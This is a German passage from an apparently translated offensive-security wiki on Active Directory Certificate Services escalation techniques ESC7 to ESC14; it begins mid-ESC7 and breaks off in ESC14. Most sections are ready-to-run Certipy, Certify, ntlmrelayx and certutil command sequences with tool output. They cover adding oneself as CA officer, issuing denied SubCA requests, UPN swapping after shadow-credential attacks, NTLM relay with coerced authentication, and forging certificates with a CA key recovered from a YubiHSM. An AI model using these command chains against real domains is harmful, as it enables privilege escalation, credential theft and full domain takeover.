Die Technik beruht darauf, dass Benutzer mit dem Zugriffsrecht `Manage CA` _und_ `Manage Certificates` **fehlgeschlagene Zertifikatanforderungen ausstellen** können. Die Zertifikatvorlage **`SubCA`** ist **für ESC1 anfällig**, aber **nur Administratoren** können die Vorlage für die Zertifikatanforderung verwenden. Ein **Benutzer** kann also die **`SubCA`** -Vorlage zur Zertifikatanforderung **beantragen** – was **abgelehnt** wird –, die **anschließend vom Manager ausgestellt wird**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Missbrauch

Sie können **sich selbst das Zugriffsrecht `Manage Certificates`** erteilen, indem Sie Ihren Benutzer als neuen Officer hinzufügen.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Die Vorlage **`SubCA`** kann mithilfe des Parameters `-enable-template` **auf der CA aktiviert werden** . Standardmäßig ist die Vorlage `SubCA` aktiviert.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Wenn wir die Voraussetzungen für diesen Angriff erfüllt haben, können wir damit beginnen, **ein Zertifikat auf Grundlage der Vorlage `SubCA` anzufordern**.

**Diese Anfrage wird abgelehn**t, aber wir speichern den privaten Schlüssel und notieren die Anforderungs-ID.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Mit unseren Berechtigungen **`Manage CA` und `Manage Certificates`** können wir die **fehlgeschlagene Zertifikats** anforderung anschließend mit dem Befehl `ca` und dem Parameter `-issue-request <request ID>` ausstellen.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Und schließlich können wir das **ausgestellte Zertifikat abrufen** – mit dem Befehl `req` und dem Parameter `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Angriff 3 – Missbrauch von „Manage Certificates“ über Erweiterungen (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Erklärung

Zusätzlich zu den klassischen ESC7-Angriffen (Aktivieren von EDITF-Attributen oder Genehmigen ausstehender Anforderungen) hat **Certify 2.0** eine völlig neue Angriffsmöglichkeit aufgezeigt, für die lediglich die Rolle *Manage Certificates* (auch **Certificate Manager / Officer** genannt) auf der Enterprise-CA erforderlich ist.<sup>[[3]](#references)</sup>

Die RPC-Methode `ICertAdmin::SetExtension` kann von jedem Prinzipal ausgeführt werden, der über die Berechtigung *Manage Certificates* verfügt.  Während die Methode traditionell von legitimen Zertifizierungsstellen verwendet wurde, um Erweiterungen für **ausstehende** Anträge zu aktualisieren, kann ein Angreifer sie missbrauchen, um eine **nicht standardmäßige Zertifikatserweiterung anzufügen** (z. B. eine benutzerdefinierte OID für eine Zertifikatausstellungsrichtlinie wie `1.1.1.1`) an einen Antrag anzuhängen, der auf Genehmigung wartet.

Da die Zielvorlage **keinen Standardwert für diese Erweiterung definiert**, überschreibt die CA den vom Angreifer kontrollierten Wert NICHT, wenn die Anforderung schließlich ausgestellt wird. Das resultierende Zertifikat enthält daher eine vom Angreifer gewählte Erweiterung, die Folgendes bewirken kann:

* Anforderungen an Anwendungs- bzw. Ausstellungsrichtlinien anderer verwundbarer Vorlagen erfüllen (und so eine Rechteausweitung ermöglichen).
* Zusätzliche EKUs oder Richtlinien einschleusen, die dem Zertifikat in Drittanbietersystemen unerwartetes Vertrauen verleihen.

Kurz gesagt: *Manage Certificates* – bislang als die „weniger mächtige“ Hälfte von ESC7 betrachtet – lässt sich nun zur vollständigen Rechteausweitung oder zur langfristigen Persistenz nutzen, ohne die CA-Konfiguration anzutasten oder das restriktivere Recht *Manage CA* zu benötigen.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Missbrauch dieser Angriffsmöglichkeit mit Certify 2.0

1. **Eine Zertifikatsanforderung einreichen, die *ausstehend* bleibt.** Dies lässt sich mit einer Vorlage erzwingen, die eine Genehmigung durch einen Manager erfordert:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Eine benutzerdefinierte Erweiterung an die ausstehende Anforderung anhängen** – mit dem neuen Befehl `manage-ca`:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Wenn die Vorlage die Erweiterung „Zertifikatausstellungsrichtlinien“ nicht bereits definiert, bleibt der oben genannte Wert nach der Ausstellung erhalten.

3. **Die Anforderung ausstellen** (falls Ihre Rolle auch über Genehmigungsrechte für *Manage Certificates* verfügt) oder warten, bis ein Operator sie genehmigt. Laden Sie nach der Ausstellung das Zertifikat herunter:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Das resultierende Zertifikat enthält nun die bösartige Ausstellungsrichtlinien-OID und kann für nachfolgende Angriffe verwendet werden (z. B. ESC13, Rechteausweitung in der Domäne usw.).

> HINWEIS: Derselbe Angriff lässt sich mit Certipy ≥ 4.7 über den Befehl `ca` und den Parameter `-set-extension` ausführen.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>NTLM-Relay zu AD-CS-HTTP-Endpunkten – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Erklärung

> [!TIP]
> In Umgebungen, in denen **AD CS installiert ist**, ein **verwundbarer Webregistrierungsendpunkt** vorhanden ist und mindestens eine **Zertifikatvorlage veröffentlicht ist** , die **die Registrierung von Domänencomputern und Clientauthentifizierung** erlaubt (wie die Standardvorlage **`Machine`** ), kann **jeder Computer mit aktivem Spooler-Dienst von einem Angreifer kompromittiert werden**!

AD CS unterstützt mehrere **HTTP-basierte Registrierungsmethoden** , die über zusätzliche Serverrollen verfügbar sind, welche Administratoren installieren können. Diese Schnittstellen für die HTTP-basierte Zertifikatregistrierung sind anfällig für **NTLM-Relay-Angriffe**. Ein Angreifer kann von einem **kompromittierten Computer aus jedes AD-Konto imitieren, das sich über eingehendes NTLM authentifiziert**. Während der Angreifer das Opferkonto imitiert, kann er über diese Webschnittstellen **ein Clientauthentifizierungszertifikat mithilfe der Zertifikatvorlagen `User` oder `Machine` anfordern**.

- Die **Webregistrierungsschnittstelle** (eine ältere ASP-Anwendung, verfügbar unter `http://<caserver>/certsrv/`), verwendet standardmäßig ausschließlich HTTP und bietet somit keinen Schutz vor NTLM-Relay-Angriffen. Außerdem lässt sie über ihren HTTP-Autorisierungsheader ausdrücklich nur die NTLM-Authentifizierung zu, wodurch sicherere Authentifizierungsmethoden wie Kerberos nicht verwendet werden können.
- Der **Certificate Enrollment Service** (CES), der Webdienst **Certificate Enrollment Policy** (CEP) und der **Network Device Enrollment Service** (NDES) unterstützen standardmäßig die Negotiate-Authentifizierung über ihren HTTP-Autorisierungsheader. Die Negotiate-Authentifizierung **unterstützt sowohl** Kerberos als auch **NTLM**, sodass ein Angreifer bei Relay-Angriffen die Authentifizierung auf **NTLM herabstufen** kann. Obwohl diese Webdienste HTTPS standardmäßig aktivieren, **schützt HTTPS allein nicht vor NTLM-Relay-Angriffen**. Schutz vor NTLM-Relay-Angriffen bei HTTPS-Diensten ist nur möglich, wenn HTTPS mit Channel Binding kombiniert wird. Bedauerlicherweise aktiviert AD CS in IIS nicht den erweiterten Authentifizierungsschutz (Extended Protection for Authentication), der für Channel Binding erforderlich ist.<sup>[[6]](#references)</sup>

Ein häufiges **Problem** bei NTLM-Relay-Angriffen sind die **kurze Dauer von NTLM-Sitzungen** und die Tatsache, dass der Angreifer nicht mit Diensten interagieren kann, die **NTLM-Signierung erfordern**.

Diese Einschränkung lässt sich jedoch überwinden, indem ein NTLM-Relay-Angriff genutzt wird, um ein Zertifikat für den Benutzer zu erhalten. Denn die Gültigkeitsdauer des Zertifikats bestimmt die Sitzungsdauer, und das Zertifikat kann mit Diensten verwendet werden, die **NTLM-Signierung voraussetzen**. Eine Anleitung zur Verwendung eines gestohlenen Zertifikats finden Sie hier:


{{#ref}}
account-persistence.md
{{#endref}}

Eine weitere Einschränkung von NTLM-Relay-Angriffen besteht darin, dass sich **ein vom Angreifer kontrollierter Computer bei einem Opferkonto authentifizieren muss**. Der Angreifer kann entweder warten oder versuchen, diese Authentifizierung zu **erzwingen** :


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Missbrauch**

[**Certify**](https://github.com/GhostPack/Certify)’s `cas` listet **aktivierte HTTP-Endpunkte von AD CS** auf:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Die Eigenschaft `msPKI-Enrollment-Servers` wird von Unternehmenszertifizierungsstellen (CAs) verwendet, um Endpunkte des Certificate Enrollment Service (CES) zu speichern. Diese Endpunkte lassen sich mit dem Tool **Certutil.exe** analysieren und auflisten:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Missbrauch mit Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Missbrauch mit [Certipy](https://github.com/ly4k/Certipy)

Certipy fordert standardmäßig ein Zertifikat auf Grundlage der Vorlage `Machine` oder `User` an, je nachdem, ob der weitergeleitete Kontoname mit `$` endet. Eine andere Vorlage kann mit dem Parameter `-template` angegeben werden.

Anschließend kann eine Technik wie [PetitPotam](https://github.com/ly4k/PetitPotam) verwendet werden, um die Authentifizierung zu erzwingen. Bei Domänencontrollern muss `-template DomainController` angegeben werden.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Keine Sicherheitserweiterung – ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Erklärung

Der Wert **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) für **`msPKI-Enrollment-Flag`**, bekannt als ESC9, lässt die SID-Erweiterung `szOID_NTDS_CA_SECURITY_EXT` in einem Zertifikat weg. Ältere ESC9-Beispiele beruhen auf dem Kompatibilitätsverhalten des KDC (`StrongCertificateBindingEnforcement=1`) oder einem separaten schwachen Schannel-Zuordnungsweg. Der Wert `1` ist eine **historische Kompatibilitätseinstellung**, keine aktuelle Standardeinstellung: Microsoft zufolge wird die KDC-Überschreibung seit dem Windows-Sicherheitsupdate vom 9. September 2025 nicht mehr unterstützt. Prüfen Sie vor der Anwendung eines älteren Vorgehens die tatsächlich installierten Updates und den Authentifizierungsendpunkt des Ziels.<sup>[[7]](#references)</sup> Siehe [Microsofts Leitlinien zur Einführung](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Zu den Bedingungen, unter denen die Einstellung dieses Flags relevant wird, gehören:

- Bei einem älteren, kompatiblen KDC erlaubt die wirksame Zertifikatsbindungsrichtlinie die Zuordnung; alternativ aktiviert der Schannel-Endpunkt separat die UPN-Zuordnung über das Bit `0x4` von `CertificateMappingMethods`.
- Das Zertifikat ist in der Einstellung `msPKI-Enrollment-Flag` mit dem Flag `CT_FLAG_NO_SECURITY_EXTENSION` gekennzeichnet.
- Das Zertifikat enthält eine beliebige EKU für die Clientauthentifizierung.
- Für ein beliebiges Konto, das kompromittiert werden soll, sind `GenericWrite`-Berechtigungen vorhanden.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Angriffsszenario

Angenommen, `John@corp.local` verfügt über `GenericWrite`-Berechtigungen für `Jane@corp.local` und möchte `Administrator@corp.local` kompromittieren. Die Zertifikatvorlage `ESC9`, für die sich `Jane@corp.local` anmelden darf, ist in ihrer Einstellung `msPKI-Enrollment-Flag` mit dem Flag `CT_FLAG_NO_SECURITY_EXTENSION` konfiguriert.

Zunächst wird mithilfe von Shadow Credentials der Hash von `Jane` erlangt, ermöglicht durch `John`s `GenericWrite`-Berechtigung:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Anschließend wird `Jane`s `userPrincipalName` in `Administrator` geändert, wobei der Domänenteil `@corp.local` bewusst weggelassen wird:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Diese Änderung verstößt nicht gegen die Einschränkungen, da `Administrator@corp.local` weiterhin von `Administrator`s `userPrincipalName` abweicht.

Danach wird die als verwundbar gekennzeichnete Zertifikatvorlage `ESC9` von `Jane` angefordert:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Es ist zu beachten, dass das `userPrincipalName` des Zertifikats `Administrator` enthält, jedoch keine „Objekt-SID“.

`Jane`s `userPrincipalName` wird dann auf den ursprünglichen Wert `Jane@corp.local` zurückgesetzt:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Bei einem Authentifizierungsversuch mit dem ausgestellten Zertifikat wird nun der NT-Hash von `Administrator@corp.local` ausgegeben. Der Befehl muss aufgrund der fehlenden Domänenangabe im Zertifikat `-domain <domain>` enthalten:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Schwache Zertifikatszuordnungen – ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Erklärung

Im Zusammenhang mit ESC10 werden häufig zwei unterschiedliche Richtlinien zur Zertifikatszuordnung erörtert. Prüfen Sie die Einstellung auf dem Endpunkt, der die betreffende Authentifizierung tatsächlich verarbeitet:

- `CertificateMappingMethods` von Schannel unter `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` steuert die Zuordnung von TLS-Clientzertifikaten auf dem Anwendungsserver. Das UPN-Bit ist `0x4`; auf aktualisierten Systemen lautet der Standardwert `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` unter `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` steuerte historisch die Kompatibilität der Kerberos-Zertifikatbindung. Der Wert `1` ist kein verlässlicher aktueller Standardwert, und Microsoft hat die Unterstützung für diese Überschreibung mit dem Windows-Sicherheitsupdate vom 9. September 2025 eingestellt. Sein Status beschreibt nicht für sich genommen die UPN-Zuordnung von Schannel.<sup>[[7]](#references)</sup>

**Fall 1**

Wenn ein älterer KDC historisch gesehen `StrongCertificateBindingEnforcement=0` berücksichtigt hat: Prüfen Sie den Update-Stand, da die Überschreibung auf aktuell gepatchten Systemen nicht mehr unterstützt wird.

**Fall 2**

Wenn beim Schannel-Endpunkt für Clientzertifikate das UPN-Bit (`0x4`) von `CertificateMappingMethods` aktiviert ist. Dies ist eine separate Einstellung von der KDC-Durchsetzung der starken Bindung und erfordert weiterhin ein für die Registrierung geeignetes Clientauthentifizierungszertifikat sowie wirksame Kontrolle über das zugeordnete Kontoattribut.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Missbrauchsfall 1

In einer älteren Bereitstellung, in der der KDC `StrongCertificateBindingEnforcement=0` noch berücksichtigt, kann die Kontrolle über den `userPrincipalName` eines Kontos Teil eines Pfads mit schwacher Zuordnung zu einem anderen Konto sein. Die erforderliche Zertifikatregistrierung, Zuordnung, Zielidentität und erfolgreiche Authentifizierung müssen separat überprüft werden; ein `GenericWrite`-ACE oder ein Registrierungswert allein belegt keine Kontoübernahme.

Ein Angreifer mit `GenericWrite`-Berechtigungen für `Jane@corp.local` versucht beispielsweise, `Administrator@corp.local` zu kompromittieren. Das Verfahren ähnelt ESC9 und ermöglicht die Verwendung einer beliebigen Zertifikatvorlage.

Zunächst wird mithilfe von Shadow Credentials der Hash von `Jane` abgerufen, wobei `GenericWrite` ausgenutzt wird.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Anschließend wird `userPrincipalName` von `Jane` in `Administrator` geändert; der Teil `@corp.local` wird absichtlich weggelassen, um einen Verstoß gegen eine Einschränkung zu vermeiden.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Danach wird als `Jane` mithilfe der Standardvorlage `User` ein Zertifikat angefordert, das die Clientauthentifizierung ermöglicht.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Anschließend wird `userPrincipalName` von `Jane` auf den ursprünglichen Wert `Jane@corp.local` zurückgesetzt.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Bei der Authentifizierung mit dem erhaltenen Zertifikat wird der NT-Hash von `Administrator@corp.local` ausgegeben. Da das Zertifikat keine Domänenangaben enthält, muss die Domäne im Befehl angegeben werden.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Missbrauchsfall 2

Wenn `CertificateMappingMethods` das `UPN`-Bit (`0x4`) enthält, kann ein Konto A mit `GenericWrite`-Berechtigungen jedes Konto B kompromittieren, für das die Eigenschaft `userPrincipalName` fehlt. Dazu gehören Computerkonten und der integrierte Domänenadministrator `Administrator`.

In diesem Fall besteht das Ziel darin, `DC$@corp.local` zu kompromittieren. Zunächst wird mithilfe von Shadow Credentials der Hash von `Jane` abgerufen, wobei `GenericWrite` ausgenutzt wird.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

Anschließend wird `userPrincipalName` von `Jane` auf `DC$@corp.local` gesetzt.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Als `Jane` wird mithilfe der Standardvorlage `User` ein Zertifikat für die Clientauthentifizierung angefordert.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Nach diesem Vorgang wird `userPrincipalName` von `Jane` auf den ursprünglichen Wert zurückgesetzt.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Für die Authentifizierung über Schannel wird Certipys Option `-ldap-shell` verwendet. Die erfolgreiche Authentifizierung wird als `u:CORP\DC$` angezeigt.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Über die LDAP-Shell ermöglichen Befehle wie `set_rbcd` Resource-Based Constrained Delegation-Angriffe (RBCD), durch die möglicherweise der Domänencontroller kompromittiert werden kann.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Diese Schwachstelle betrifft auch jedes Benutzerkonto ohne `userPrincipalName` oder bei dem dieser nicht mit `sAMAccountName` übereinstimmt. Das standardmäßige Konto `Administrator@corp.local` ist aufgrund seiner erhöhten LDAP-Berechtigungen und des standardmäßig fehlenden `userPrincipalName` ein besonders attraktives Ziel.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLM an ICPR weiterleiten – ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Erklärung

Wenn der CA-Server nicht mit `IF_ENFORCEENCRYPTICERTREQUEST` konfiguriert ist, können NTLM-Relay-Angriffe ohne Signierung über den RPC-Dienst durchgeführt werden. [Referenz hier](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Mit `certipy` können Sie ermitteln, ob `Enforce Encryption for Requests` deaktiviert ist. In diesem Fall zeigt certipy `ESC11`-Schwachstellen an.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Angriffsszenario

Dazu muss ein Relay-Server eingerichtet werden:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Hinweis: Bei Domänencontrollern muss `-template` in DomainController angegeben werden.

Oder Sie verwenden [Sploutchys Fork von Impacket](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Shell-Zugriff auf eine ADCS-Zertifizierungsstelle mit YubiHSM – ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Erklärung

Administratoren können die Zertifizierungsstelle so einrichten, dass sie den Schlüssel auf einem externen Gerät wie dem „Yubico YubiHSM2“ speichert.

Wenn das USB-Gerät über einen USB-Anschluss mit dem CA-Server verbunden ist – oder über einen USB-Geräteserver, falls der CA-Server eine virtuelle Maschine ist –, benötigt der Key Storage Provider einen Authentifizierungsschlüssel (manchmal auch als „Passwort“ bezeichnet), um Schlüssel im YubiHSM zu erzeugen und zu verwenden.

Dieser Schlüssel bzw. dieses Passwort wird unter `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` unverschlüsselt in der Registrierung gespeichert.

Referenz [hier](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Angriffsszenario

Wenn der private Schlüssel der Zertifizierungsstelle auf einem physischen USB-Gerät gespeichert ist und Sie Shell-Zugriff erhalten haben, lässt sich der Schlüssel wiederherstellen.

Zuerst müssen Sie das Zertifikat der Zertifizierungsstelle beschaffen (es ist öffentlich) und anschließend:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Verwenden Sie abschließend den Befehl certutil `-sign`, um mithilfe des Zertifikats der Zertifizierungsstelle und ihres privaten Schlüssels ein beliebiges neues Zertifikat zu fälschen.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Missbrauch von OID-Gruppenverknüpfungen – ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Erklärung

Mit dem Attribut `msPKI-Certificate-Policy` kann eine Ausstellungsrichtlinie zur Zertifikatvorlage hinzugefügt werden. Die Objekte `msPKI-Enterprise-Oid`, die für die Ausstellungsrichtlinien zuständig sind, können im Configuration Naming Context (CN=OID,CN=Public Key Services,CN=Services) des PKI-OID-Containers gefunden werden. Eine Richtlinie kann über das Attribut `msDS-OIDToGroupLink` dieses Objekts mit einer AD-Gruppe verknüpft werden. Dadurch kann ein System einen Benutzer, der das Zertifikat vorlegt, so autorisieren, als wäre er Mitglied der Gruppe. [Referenz hier](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Mit anderen Worten: Wenn ein Benutzer die Berechtigung hat, ein Zertifikat anzufordern, und das Zertifikat mit einer OID-Gruppe verknüpft ist, kann der Benutzer die Berechtigungen dieser Gruppe erben.

Verwenden Sie [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1), um OIDToGroupLink zu finden:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Angriffsszenario

Um eine Benutzerberechtigung zu finden, kann `certipy find` oder `Certify.exe find /showAllPermissions` verwendet werden.

Wenn `John` die Berechtigung hat, `VulnerableTemplate` anzufordern, kann der Benutzer die Berechtigungen der Gruppe `VulnerableGroup` erben.

Dazu muss lediglich die Vorlage angegeben werden; der Benutzer erhält dann ein Zertifikat mit den Berechtigungen von OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Missbrauch expliziter Zertifikatszuordnungen — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Erklärung

Die Beschreibung unter https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping ist bemerkenswert ausführlich. Nachfolgend ein Zitat des Originaltexts.<sup>[[14]](#references)</sup>

ESC14 behandelt Schwachstellen, die durch eine „schwache explizite Zertifikatszuordnung“ entstehen, insbesondere durch den Missbrauch oder die unsichere Konfiguration des Attributs `altSecurityIdentities` für Benutzer- oder Computerkonten in Active Directory. Dieses mehrwertige Attribut ermöglicht Administratoren, X.509-Zertifikate manuell einem AD-Konto für Authentifizierungszwecke zuzuordnen. Wenn diese expliziten Zuordnungen festgelegt sind, können sie die standardmäßige Zertifikatszuordnungslogik überschreiben, die sich in der Regel auf UPNs oder DNS-Namen im SAN des Zertifikats oder auf die SID in der Sicherheitserweiterung `szOID_NTDS_CA_SECURITY_EXT` stützt.

